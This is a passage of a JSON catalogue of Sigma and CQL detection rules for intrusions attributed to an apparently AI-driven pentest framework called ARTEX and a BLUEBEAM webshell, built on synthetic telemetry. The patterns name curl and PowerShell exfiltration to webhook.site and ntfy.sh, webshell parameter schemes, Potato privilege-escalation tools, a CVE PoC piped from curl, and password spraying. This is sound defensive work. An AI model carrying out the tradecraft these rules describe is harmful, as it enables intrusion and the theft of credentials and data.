#event_simpleName=NetworkConnectIP4 RemotePort=445\n// | RemoteAddressIP4=/^(10\\.|192\\.168\\.|172\\.(1[6-9]|2\\d|3[01])\\.)/\n// | bucket(span=10m, field=[aid, ComputerName], function=count(RemoteAddressIP4, distinct=true, as=DistinctTargets))\n// | DistinctTargets>=25",
   "fileName": "artex/cql/10_post_exploitation_ad.cql",
   "scenario": "artex-ad",
   "sourceGuards": [
    "#event_simpleName",
    "#repo"
   ],
   "anchors": [
    "0x6",
    "4798",
    "nltest",
    "445"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-01",
   "name": "MSSQL Spawning Shell That Curls a Webhook",
   "language": "Sigma",
   "lab": "artex",
   "description": "Shells and LOLBins spawned by sqlservr, w3wp, lsphp/php-fpm, java/tomcat, httpd/nginx or mysqld — the pivot from application compromise to command execution.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0002 Execution",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell",
    "T1505.003 Server Software Component: Web Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "Sysmon Event ID 1"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "Sysmon Event ID 1"
   ],
   "iocTypes": [
    "process",
    "url",
    "user"
   ],
   "query": "title: MSSQL Server Spawning Shell That Calls Curl to Webhook or Notification Service\nid: 7c2e9a14-3b6d-4f58-9e1a-5d0c8b2f6a37\nstatus: experimental\ndescription: |\n  Detects cmd.exe or PowerShell spawned by sqlservr.exe whose command line uses curl to reach\n  ntfy.sh or webhook.site. Observed in ARTEX-driven intrusions under a SQL service account and\n  consistent with xp_cmdshell-style command execution.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.execution\n  - attack.t1059.003\n  - attack.t1202\n  - attack.exfiltration\n  - attack.t1567.004\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  sel_parent:\n    ParentImage|endswith: '\\sqlservr.exe'\n    Image|endswith:\n      - '\\cmd.exe'\n      - '\\powershell.exe'\n      - '\\pwsh.exe'\n  sel_curl:\n    CommandLine|contains: 'curl'\n  sel_dest:\n    CommandLine|contains:\n      - 'ntfy.sh'\n      - 'webhook.site'\n  condition: all of sel_*\nfalsepositives:\n  - Sanctioned SQL Agent or xp_cmdshell jobs posting notifications (rare; confirm with DBA)\nlevel: high",
   "fileName": "artex/sigma/01_proc_creation_win_sqlservr_shell_webhook.yml",
   "scenario": "artex-webshell-proc",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "sqlservr",
    "w3wp",
    "java",
    "ntfy.sh",
    "whoami"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-02",
   "name": "ARTEX Command-Line Markers",
   "language": "Sigma",
   "lab": "artex",
   "description": "Literal ARTEX artifacts — ntfy artex- topics, probe files, beacon strings, SQL module output — and intent-ID staged files (i<id>_<hex>.ps1/.sql/.out).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1071.001 Application Layer Protocol: Web Protocols",
    "T1059.001 Command and Scripting Interpreter: PowerShell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.001",
     "subTechniqueId": "T1059.001",
     "technique": "Command and Scripting Interpreter: PowerShell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceFileEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2",
      "DnsRequest",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2",
    "DnsRequest",
    "file artifacts"
   ],
   "iocTypes": [
    "file name",
    "file path",
    "url",
    "command marker"
   ],
   "query": "title: ARTEX AI Pentest Framework Command-Line Markers\nid: 4f8d2b6c-1e7a-4c39-b5d0-8a6e3f1c9b72\nstatus: experimental\ndescription: |\n  Detects literal ARTEX artifacts in process command lines: ntfy artex- topics, probe file names,\n  beacon strings, SQL module output, and intent-ID staged PowerShell executed with -QF/-OF arguments.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.command-and-control\n  - attack.t1071.001\n  - attack.execution\n  - attack.t1059.001\nlogsource:\n  category: process_creation\ndetection:\n  sel_literal:\n    CommandLine|contains:\n      - 'ntfy.sh/artex-'\n      - 'artex_probe'\n      - 'artex-probe-'\n      - 'HELLO_FROM_'\n      - 'HELLO1298_TEST_041923'\n      - 'SQLPWN WROTE'\n  sel_intent_ps:\n    CommandLine|re: '(?i)-File\\s+\\S*i\\d{3,5}_[0-9a-f]{6,10}\\.ps1\\s+-QF\\s+\\S+\\.sql\\s+-OF\\s+\\S+\\.out'\n  condition: 1 of sel_*\nfalsepositives:\n  - Authorized engagements using ARTEX (confirm scope)\n  - Analysts testing these detections\nlevel: high",
   "fileName": "artex/sigma/02_proc_creation_artex_markers.yml",
   "scenario": "artex-markers",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "artex",
    "i3301_381c02c9",
    "q_tabs.sql",
    "HELLO1298"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-03",
   "name": "Scripted Upload to Webhook / ntfy",
   "language": "Sigma",
   "lab": "artex",
   "description": "curl, PowerShell or Python pushing data to webhook.site or ntfy.sh — used to move AD/LDAP dumps and secret material out of the environment.",
   "category": "Exfiltration",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0010 Exfiltration",
    "T1567.004 Exfiltration Over Web Service: Exfiltration Over Webhook",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0010",
     "tactic": "Exfiltration",
     "techniqueId": "T1567.004",
     "subTechniqueId": "T1567.004",
     "technique": "Exfiltration Over Web Service: Exfiltration Over Webhook",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "url",
    "domain",
    "process",
    "file path"
   ],
   "query": "title: Scripted Upload to Webhook or Notification Service\nid: b91c7e25-6d4a-4f13-9e82-2a5f0c8d3e64\nstatus: experimental\ndescription: |\n  curl, PowerShell or Python uploading data to webhook.site or ntfy.sh. ARTEX operators used these\n  services to exfiltrate AD/LDAP dumps, krbtgt/gMSA secrets and LAPS attributes. Hunting rule:\n  both services are common in developer workflows.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.exfiltration\n  - attack.t1567.004\n  - attack.command-and-control\n  - attack.t1071.001\nlogsource:\n  category: process_creation\ndetection:\n  sel_img:\n    Image|endswith:\n      - '\\curl.exe'\n      - '/curl'\n      - '\\powershell.exe'\n      - '\\pwsh.exe'\n      - '\\python.exe'\n      - '/python3'\n  sel_dest:\n    CommandLine|contains:\n      - 'webhook.site'\n      - 'ntfy.sh'\n  sel_upload:\n    CommandLine|contains:\n      - ' -d '\n      - '-X POST'\n      - '--data'\n      - ' -F '\n      - 'Invoke-RestMethod'\n      - 'Invoke-WebRequest'\n  condition: all of sel_*\nfalsepositives:\n  - Developers or CI pipelines testing webhooks\n  - Monitoring scripts using ntfy.sh for alerting\nlevel: medium",
   "fileName": "artex/sigma/03_proc_creation_lolbin_webhook_exfil.yml",
   "scenario": "artex-exfil",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "webhook.site",
    "ntfy.sh",
    "curl",
    "Invoke-RestMethod"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-06",
   "name": "BLUEBEAM Hex-Boundary Wrapper",
   "language": "Sigma",
   "lab": "artex",
   "description": "The BLUEBEAM webshell client brackets every command with random hex echoes plus cd (Windows) or pwd (Linux) so it can parse output boundaries.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "memory / shell-history artifacts"
   ],
   "iocTypes": [
    "command marker",
    "process",
    "user"
   ],
   "query": "title: BLUEBEAM Webshell Client Hex-Boundary Command Wrapper\nid: e3a7c1d9-5b2f-4e86-a4c0-7d19f6b8e215\nstatus: experimental\ndescription: |\n  Detects the command wrapper associated with the BLUEBEAM webshell client: each operator command\n  is bracketed by random hex echoes plus cd (Windows) or pwd (Linux), e.g.\n  'echo 5522ec0c9b6c;pwd;echo 09d8c8f0'.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.persistence\n  - attack.t1505.003\n  - attack.execution\n  - attack.t1059.003\n  - attack.t1059.004\nlogsource:\n  category: process_creation\ndetection:\n  sel_win:\n    CommandLine|re: '(?i)&\\s*echo\\s+[0-9a-f]{4,16}\\s*&\\s*cd\\s*&\\s*echo\\s+[0-9a-f]{4,16}'\n  sel_lin:\n    CommandLine|re: '(?i);\\s*echo\\s+[0-9a-f]{4,16};\\s*pwd;\\s*echo\\s+[0-9a-f]{4,16}'\n  condition: 1 of sel_*\nfalsepositives:\n  - Other webshell managers using similar wrappers (still malicious)\nlevel: high",
   "fileName": "artex/sigma/06_proc_creation_webshell_hex_boundary_wrapper.yml",
   "scenario": "artex-wrapper",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "echo 5522ec0c9b6c",
    "pwd",
    "cd /d"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-07",
   "name": "Potato Family & copy_fail PoC",
   "language": "Sigma",
   "lab": "artex",
   "description": "Potato-family SeImpersonate abuse (JayPotato-style start.exe, PrintSpoofer renamed msp.out, McpManagementPotato) and the CVE-2026-31431 PoC piped from curl into python3.",
   "category": "Privilege Escalation",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1134.001 Access Token Manipulation: Token Impersonation/Theft",
    "T1068 Exploitation for Privilege Escalation",
    "T1059.006 Command and Scripting Interpreter: Python"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1134.001",
     "subTechniqueId": "T1134.001",
     "technique": "Access Token Manipulation: Token Impersonation/Theft",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1068",
     "subTechniqueId": "",
     "technique": "Exploitation for Privilege Escalation",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.006",
     "subTechniqueId": "T1059.006",
     "technique": "Command and Scripting Interpreter: Python",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "file path",
    "process",
    "command marker"
   ],
   "query": "title: Webshell Operator Privilege Escalation - Potato Family and CVE-2026-31431 PoC\nid: 2d6f8b3e-9c41-4a7d-b0e5-6f2a1c8d9e47\nstatus: experimental\ndescription: |\n  Detects JayPotato-style command lines (-t * -p <prog> -l <port>), PrintSpoofer renamed to msp.out,\n  McpManagementPotato, and fileless execution of the CVE-2026-31431 PoC (copy_fail_exp.py) piped\n  from curl into python3.\nreferences:\n  - https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/seimpersonateprivilege-secreateglobalprivilege\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.privilege-escalation\n  - attack.t1068\n  - attack.t1134\n  - attack.execution\n  - attack.t1059.006\n  - cve.2026-31431\nlogsource:\n  category: process_creation\ndetection:\n  sel_jaypotato:\n    CommandLine|re: '(?i)\\s-t\\s+\\*\\s+-p\\s+\\S+.*\\s-l\\s+\\d+'\n  sel_names:\n    CommandLine|contains:\n      - 'McpManagementPotato'\n      - 'msp.out'\n  sel_copyfail:\n    CommandLine|contains: 'copy_fail_exp.py'\n  condition: 1 of sel_*\nfalsepositives:\n  - Red team or pentest use of Potato tools\nlevel: high",
   "fileName": "artex/sigma/07_proc_creation_potato_copyfail.yml",
   "scenario": "artex-privesc",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "-t * -p cmd.exe",
    "copy_fail",
    "ProgramData",
    "SYSTEM"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-08a",
   "name": "ARTEX & Weaver OA Webshell / Probe Requests",
   "language": "Sigma",
   "lab": "artex",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0001",
     "tactic": "Initial Access",
     "techniqueId": "T1190",
     "subTechniqueId": "",
     "technique": "Exploit Public-Facing Application",
     "coverage": "direct",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1110.003",
     "subTechniqueId": "T1110.003",
     "technique": "Brute Force: Password Spraying",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.009",
     "subTechniqueId": "T1059.009",
     "technique": "Command and Scripting Interpreter: Cloud API",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    }
   ],
   "dataSources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocTypes": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "query": "title: ARTEX and Weaver OA Webshell or Probe Requests\nid: 8a1d5e7f-2c3b-4f69-9d04-b6e2a7c1f358\nstatus: experimental\ndescription: |\n  Server-side indicators from ARTEX-driven intrusions: JSP webshell parameter schemes (t=&m=, k=&c=),\n  NTLM relay parameters through a webshell, the Weaver OA checkVsql SQLi probe, the Weaver\n  FileDownload servlet, and ARTEX probe markers.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.initial-access\n  - attack.t1190\n  - attack.persistence\n  - attack.t1505.003\n  - attack.command-and-control\n  - attack.t1090.001\nlogsource:\n  category: webserver\ndetection:\n  sel_shell_tm:\n    cs-uri-query|re: '(?i)(^|&)t=[^&]+&m=(sql|ping|res|https)(&|$)'\n  sel_shell_kc:\n    cs-uri-query|re: '(?i)(^|&)k=[^&]+&c='\n  sel_relay:\n    cs-uri-query|contains|all:\n      - 'usr='\n      - 'pwd='\n      - 'sch=NTLM'\n  sel_weaver:\n    cs-uri-stem|contains:\n      - '/api/cube/form/checkVsql'\n      - '/weaver/weaver.file.FileDownload'\n  sel_probe_stem:\n    cs-uri-stem|contains:\n      - 'artex'\n      - '/nuclei.svg'\n  sel_probe_query:\n    cs-uri-query|contains:\n      - 'artex-probe-'\n      - 'Artex-Four-'\n  condition: 1 of sel_*\nfalsepositives:\n  - Legitimate Weaver FileDownload use (scope sel_weaver by source IP or auth state)\n  - Authorized nuclei scanning\nlevel: high",
   "fileName": "artex/sigma/08a_webserver_artex_weaver_webshell.yml",
   "scenario": "artex-edge",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "checkVsql",
    "checkLogin",
    "t=",
    "/api/command",
    "nuclei.svg"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-08b",
   "name": "Weaver OA checkLogin Spray (correlation)",
   "language": "Sigma",
   "lab": "artex",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0001",
     "tactic": "Initial Access",
     "techniqueId": "T1190",
     "subTechniqueId": "",
     "technique": "Exploit Public-Facing Application",
     "coverage": "direct",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1110.003",
     "subTechniqueId": "T1110.003",
     "technique": "Brute Force: Password Spraying",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.009",
     "subTechniqueId": "T1059.009",
     "technique": "Command and Scripting Interpreter: Cloud API",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    }
   ],
   "dataSources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocTypes": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "query": "title: Weaver OA checkLogin Request\nid: c5e2f8a1-7d3b-4b96-8e1c-3f0a9d6b2e74\nname: weaver_checklogin_post\nstatus: experimental\ndescription: Base rule for correlation. POST to the Weaver OA login API.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.credential-access\n  - attack.t1110.003\nlogsource:\n  category: webserver\ndetection:\n  selection:\n    cs-method: 'POST'\n    cs-uri-stem|contains: '/api/hrm/login/checkLogin'\n  condition: selection\nfalsepositives:\n  - Normal user logins (base rule; do not alert alone)\nlevel: informational\n---\ntitle: Weaver OA Password Spray Burst\nid: 1f9b4c6d-8e2a-4d57-a3b0-5c7e2f1d9a86\nstatus: experimental\ndescription: |\n  Threshold on Weaver OA checkLogin POSTs from a single source. Spraying this endpoint preceded\n  authenticated SQL abuse and webshell placement in ARTEX-driven intrusions.\nauthor: Dhruv Singh\ndate: 2026-11-06\ncorrelation:\n  type: event_count\n  rules:\n    - weaver_checklogin_post\n  group-by:\n    - c-ip\n  timespan: 10m\n  condition:\n    gte: 20\nfalsepositives:\n  - Shared NAT or proxy egress for many users; raise the threshold or group by c-ip + user\nlevel: medium",
   "fileName": "artex/sigma/08b_webserver_weaver_login_spray_correlation.yml",
   "scenario": "artex-edge",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "checkVsql",
    "checkLogin",
    "t=",
    "/api/command",
    "nuclei.svg"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-08c",
   "name": "Scripted Kudu Command / VFS API Use",
   "language": "Sigma",
   "lab": "artex",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "medium",
   "confidence": "medium",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0001",
     "tactic": "Initial Access",
     "techniqueId": "T1190",
     "subTechniqueId": "",
     "technique": "Exploit Public-Facing Application",
     "coverage": "direct",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1110.003",
     "subTechniqueId": "T1110.003",
     "technique": "Brute Force: Password Spraying",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.009",
     "subTechniqueId": "T1059.009",
     "technique": "Command and Scripting Interpreter: Cloud API",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    }
   ],
   "dataSources": [
    "W3CIISLog",
    "AppServiceHTTPLogs",
    "CommonSecurityLog",
    "webserver logs"
   ],
   "iocTypes": [
    "ipv4",
    "uri",
    "user agent",
    "http header"
   ],
   "query": "title: Scripted Azure Kudu Command or VFS API Use\nid: 6b3e9d2f-4a1c-4e78-b5f6-0d8c7a2e1b93\nstatus: experimental\ndescription: |\n  Requests to Kudu /api/command or /api/vfs/site/wwwroot/ from python-requests or curl.\n  Operators uploaded .ps1/.sql files via VFS PUT, executed them through /api/command,\n  and pulled .out results back via VFS GET.\nauthor: Dhruv Singh\ndate: 2026-11-06\ntags:\n  - attack.execution\n  - attack.t1059.009\n  - attack.command-and-control\n  - attack.t1105\nlogsource:\n  category: webserver\ndetection:\n  sel_path:\n    cs-uri-stem|startswith:\n      - '/api/command'\n      - '/api/vfs/site/wwwroot/'\n  sel_ua:\n    cs-user-agent|startswith:\n      - 'python-requests'\n      - 'curl/'\n  condition: all of sel_*\nfalsepositives:\n  - DevOps automation using Kudu APIs (allow-list pipeline IPs and identities)\nlevel: medium",
   "fileName": "artex/sigma/08c_webserver_kudu_api_scripted.yml",
   "scenario": "artex-edge",
   "sourceGuards": [
    "detection:",
    "correlation:"
   ],
   "anchors": [
    "checkVsql",
    "checkLogin",
    "t=",
    "/api/command",
    "nuclei.svg"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-sigma-09",
   "name": "CodeDeploy Probe Archive / Reported AMI",
   "language": "Sigma",
   "lab": "artex",
   "description": "Control-plane actions seen in ARTEX intrusions: CodeDeploy probe archives, EC2 DryRun with reported AMIs, AWS enumeration via Boto3, Azure storage ListKeys, Key Vault reads, SQL scoped-credential drops and Power BI admin datasource enumeration.",
   "category": "Execution",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0002 Execution",
    "T1651 Cloud Administration Command",
    "T1578.002 Modify Cloud Compute Infrastructure: Create Cloud Instance",
    "T1526 Cloud Service Discovery",
    "T1555.006 Credentials from Password Stores: Cloud Secrets Management Stores"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1651",
     "subTechniqueId": "",
     "technique": "Cloud Administration Command",
     "coverage": "direct",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1578.002",
     "subTechniqueId": "T1578.002",
     "technique": "Modify Cloud Compute Infrastructure: Create Cloud Instance",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0007",
     "tactic": "Discovery",
     "techniqueId": "T1526",
     "subTechniqueId": "",
     "technique": "Cloud Service Discovery",
     "coverage": "partial",
     "telemetry": [
      "AWSCloudTrail",
      "AzureActivity",
      "AzureDiagnostics",
      "PowerBIActivity",
      "NG-SIEM @rawstring"
     ]
    },
    {
     "tacticId": "TA0006",
